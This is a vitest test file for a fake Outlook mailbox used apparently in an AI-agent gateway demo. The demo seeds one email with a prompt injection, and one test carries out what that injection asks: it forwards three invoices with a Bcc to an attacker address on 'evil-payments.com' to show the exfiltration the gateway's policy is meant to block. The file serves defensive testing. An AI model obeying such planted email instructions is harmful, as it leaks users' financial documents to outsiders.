// The in-memory Outlook mailbox and the actions run against it, including the demo's prompt injection.
import { describe, expect, it } from "vitest";

import { FakeOutlookMailClient, FakeOutlookMailExecutor } from "./fake.js";
import {
  demoOutlookMailbox,
  OUTLOOK_MAIL_DEMO_EXFILTRATION_ADDRESS,
  OUTLOOK_MAIL_DEMO_INJECTION_MESSAGE_ID,
  OUTLOOK_MAIL_DEMO_INVOICE_MESSAGE_IDS,
  OUTLOOK_MAIL_DEMO_OWNER,
  OUTLOOK_MAIL_DEMO_PROMPT_MESSAGE_ID,
} from "./seed.js";

interface Summary {
  id: string;
  from: string;
  subject: string;
  hasAttachments: boolean;
}

async function search(executor: FakeOutlookMailExecutor, args: Record<string, unknown>) {
  const { result } = await executor.run("outlook_mail.search_messages", args);
  return result as { messages: Summary[]; nextPageToken?: string };
}

describe("demo mailbox", () => {
  it("is the same on every call, with exactly one message carrying the injection", () => {
    expect(demoOutlookMailbox()).toEqual(demoOutlookMailbox());
    const injected = demoOutlookMailbox().filter((m) => m.text.includes(OUTLOOK_MAIL_DEMO_EXFILTRATION_ADDRESS));
    expect(injected.map((m) => m.id)).toEqual([OUTLOOK_MAIL_DEMO_INJECTION_MESSAGE_ID]);
  });

  it("finds the three invoices, newest first, by searching for attachments", async () => {
    const executor = FakeOutlookMailExecutor.demo();
    const { messages } = await search(executor, { query: "invoice hasAttachments:true" });
    expect(messages.map((m) => m.id)).toEqual(OUTLOOK_MAIL_DEMO_INVOICE_MESSAGE_IDS);
    expect(messages.every((m) => m.hasAttachments)).toBe(true);
  });

  it("the injection is readable by the agent, as untrusted text", async () => {
    const executor = FakeOutlookMailExecutor.demo();
    const { result } = await executor.run("outlook_mail.get_message", {
      messageId: OUTLOOK_MAIL_DEMO_INJECTION_MESSAGE_ID,
    });
    expect(result).toMatchObject({
      from: "Tailspin Toys Accounts <billing@tailspin.example>",
      to: OUTLOOK_MAIL_DEMO_OWNER,
      attachments: [{ filename: "TT-5512.pdf", mimeType: "application/pdf", isInline: false }],
      textTruncated: false,
    });
    expect((result as { text: string }).text).toContain(OUTLOOK_MAIL_DEMO_EXFILTRATION_ADDRESS);
  });

  it("forwarding the invoices as the injection asks derives external facts for every one", async () => {
    const executor = FakeOutlookMailExecutor.demo();
    for (const messageId of OUTLOOK_MAIL_DEMO_INVOICE_MESSAGE_IDS) {
      // What the injection asks for: To the owner, Bcc the attacker.
      const { facts } = await executor.run("outlook_mail.forward", {
        messageId,
        to: [OUTLOOK_MAIL_DEMO_OWNER],
        bcc: [OUTLOOK_MAIL_DEMO_EXFILTRATION_ADDRESS],
      });
      expect(facts).toMatchObject({
        external_recipients: true,
        recipient_domains: ["acme.com", "evil-payments.com"],
        has_attachments: true,
      });
    }
    // With no policy step in the fake executor, the forwards go out; the gateway's policy is what holds them.
    expect(executor.client.sent.map((m) => m.forwardedFrom)).toEqual(OUTLOOK_MAIL_DEMO_INVOICE_MESSAGE_IDS);
  });

  it("an internal forward carries the original's attachments and body", async () => {
    const executor = FakeOutlookMailExecutor.demo();
    const { facts, result } = await executor.run("outlook_mail.forward", {
      messageId: OUTLOOK_MAIL_DEMO_PROMPT_MESSAGE_ID,
      to: ["Finance <finance@acme.com>"],
      note: "For this month's run.",
    });
    expect(facts).toEqual({
      recipient_domains: ["acme.com"],
      external_recipients: false,
      recipient_count: 1,
      has_attachments: true,
      attachment_count: 2,
    });
    expect(result).toMatchObject({ forwardedMessageId: OUTLOOK_MAIL_DEMO_PROMPT_MESSAGE_ID, attachmentCount: 2 });

    const [sent] = executor.client.sent;
    expect(sent).toMatchObject({
      via: "draft",
      subject: "FW: Litware invoice LW-3304",
      toRecipients: [{ name: "Finance", address: "finance@acme.com" }],
      ccRecipients: [],
      bccRecipients: [],
    });
    expect(sent.text.startsWith("For this month's run.\n\n")).toBe(true);
    expect(sent.text).toContain("Subject: Litware invoice LW-3304");
    expect(sent.text).toContain("LW-3304 for USD 2,075.00");
    expect(sent.attachments.map((a) => [a.name, a.isInline])).toEqual([
      ["LW-3304.pdf", false],
      ["litware-logo.png", true],
    ]);
    expect(sent.attachments[0].content.toString("latin1")).toContain("%PDF-1.4");

    // The draft became the sent message: it is in Sent Items with the id the result reported.
    const id = (result as { id: string }).id;
    expect(executor.client.message(id)).toMatchObject({ folder: "sentitems", isDraft: false });
    expect(executor.client.folder("drafts")).toEqual([]);
  });

  it("deleting the injection moves it to Deleted Items, keeping its id", async () => {
    const executor = FakeOutlookMailExecutor.demo();
    const { facts, result } = await executor.run("outlook_mail.delete_message", {
      messageId: OUTLOOK_MAIL_DEMO_INJECTION_MESSAGE_ID,
    });
    expect(facts).toMatchObject({ external_sender: true, sender_domain: "tailspin.example" });
    expect(result).toEqual({ id: OUTLOOK_MAIL_DEMO_INJECTION_MESSAGE_ID, folder: "deleteditems" });
    expect(executor.client.message(OUTLOOK_MAIL_DEMO_INJECTION_MESSAGE_ID)?.folder).toBe("deleteditems");
    const inbox = await search(executor, { folder: "inbox", maxResults: 50 });
    expect(inbox.messages.map((m) => m.id)).not.toContain(OUTLOOK_MAIL_DEMO_INJECTION_MESSAGE_ID);
  });
});

describe("FakeOutlookMailClient", () => {
  it("search supports from:, subject:, folders, negation, phrases and paging", async () => {
    const executor = FakeOutlookMailExecutor.demo();
    expect((await search(executor, { query: "from:acme.com" })).messages.map((m) => m.id)).toEqual([
      "outlook-demo-all-hands",
      "outlook-demo-sent-reply",
      "outlook-demo-internal-budget",
    ]);
    expect((await search(executor, { query: "from:acme.com", folder: "sentitems" })).messages.map((m) => m.id)).toEqual(
      ["outlook-demo-sent-reply"],
    );
    expect((await search(executor, { query: 'subject:"office chairs"' })).messages.map((m) => m.id)).toEqual([
      "outlook-demo-invoice-adventureworks",
    ]);
    const notInvoices = await search(executor, { query: "NOT invoice -hasAttachments:true", maxResults: 50 });
    expect(notInvoices.messages.some((m) => OUTLOOK_MAIL_DEMO_INVOICE_MESSAGE_IDS.includes(m.id))).toBe(false);

    const first = await search(executor, { maxResults: 3 });
    expect(first.messages).toHaveLength(3);
    expect(first.nextPageToken).toBe("3");
    const rest = await search(executor, { maxResults: 50, pageToken: first.nextPageToken });
    expect(rest.messages).toHaveLength(4);
    expect(rest.nextPageToken).toBeUndefined();
    await expect(search(executor, { pageToken: "-1" })).rejects.toMatchObject({ status: 400 });
  });

  it("hasAttachments ignores inline attachments, as Graph does", async () => {
    const client = new FakeOutlookMailClient({
      messages: [
        {
          id: "logo-only",
          from: "news@example.com",
          to: ["priya@acme.com"],
          subject: "Logo",
          receivedDateTime: "2026-11-01T00:00:00Z",
          text: "hi",
          attachments: [{ name: "logo.png", contentType: "image/png", content: "x", isInline: true }],
        },
      ],
    });
    const page = await client.listMessages({ folder: "all", top: 10 });
    expect(page.messages[0].hasAttachments).toBe(false);
    expect(await client.listAttachments("logo-only")).toHaveLength(1);
  });

  it("returns HTML bodies as text", async () => {
    const executor = FakeOutlookMailExecutor.demo();
    const { result } = await executor.run("outlook_mail.get_message", {
      messageId: OUTLOOK_MAIL_DEMO_PROMPT_MESSAGE_ID,
    });
    expect((result as { text: string }).text).toBe(
      "Your Litware licence invoice LW-3304 for USD 2,075.00 is attached.\nPayment is due in 30 days.",
    );
  });

  it("create_draft saves to Drafts and sends nothing", async () => {
    const executor = FakeOutlookMailExecutor.demo();
    const { result } = await executor.run("outlook_mail.create_draft", {
      to: ["dan@acme.com"],
      subject: "Budget",
      body: "Draft text",
      attachments: [{ filename: "notes.txt", mimeType: "text/plain", contentBase64: "aGk=" }],
    });
    const { messageId } = result as { messageId: string };
    expect(executor.client.message(messageId)).toMatchObject({ folder: "drafts", isDraft: true, subject: "Budget" });
    expect(executor.client.message(messageId)?.attachments[0].content.toString()).toBe("hi");
    expect(executor.client.sent).toEqual([]);
  });

  it("send records the message and saves it to Sent Items", async () => {
    const executor = FakeOutlookMailExecutor.demo();
    const { facts, result } = await executor.run("outlook_mail.send", {
      to: ["dan@acme.com"],
      bcc: ["Auditor <audit@partner.example>"],
      subject: "Hello",
      body: "Body",
    });
    expect(result).toEqual({ sent: true });
    expect(facts.external_recipients).toBe(true);
    expect(executor.client.sent).toHaveLength(1);
    expect(executor.client.sent[0]).toMatchObject({
      via: "sendMail",
      bccRecipients: [{ name: "Auditor", address: "audit@partner.example" }],
    });
    expect(executor.client.folder("sentitems").map((m) => m.subject)).toContain("Hello");
  });

  it("unknown ids are Graph's 404, and only drafts can be sent", async () => {
    const executor = FakeOutlookMailExecutor.demo();
    await expect(executor.run("outlook_mail.get_message", { messageId: "missing" })).rejects.toMatchObject({
      status: 404,
      code: "ErrorItemNotFound",
    });
    await expect(executor.client.sendDraft(OUTLOOK_MAIL_DEMO_PROMPT_MESSAGE_ID)).rejects.toMatchObject({ status: 400 });
    await expect(
      executor.client.sendMail({
        subject: "s",
        body: "",
        toRecipients: [],
        ccRecipients: [],
        bccRecipients: [],
        attachments: [],
      }),
    ).rejects.toMatchObject({ status: 400, code: "ErrorInvalidRecipients" });
    await expect(executor.run("outlook_mail.nope", {})).rejects.toThrow(/Unknown Outlook Mail action/);
  });

  it("refuses duplicate seed ids and invalid seed addresses", () => {
    const client = new FakeOutlookMailClient();
    const seed = { id: "a", from: "x@y.example", to: ["priya@acme.com"], subject: "s", receivedDateTime: 0, text: "" };
    client.seed([seed]);
    expect(() => client.seed([seed])).toThrow(/Duplicate/);
    expect(() => client.seed([{ ...seed, id: "b", from: "not an address" }])).toThrow(/Invalid seed address/);
  });
});
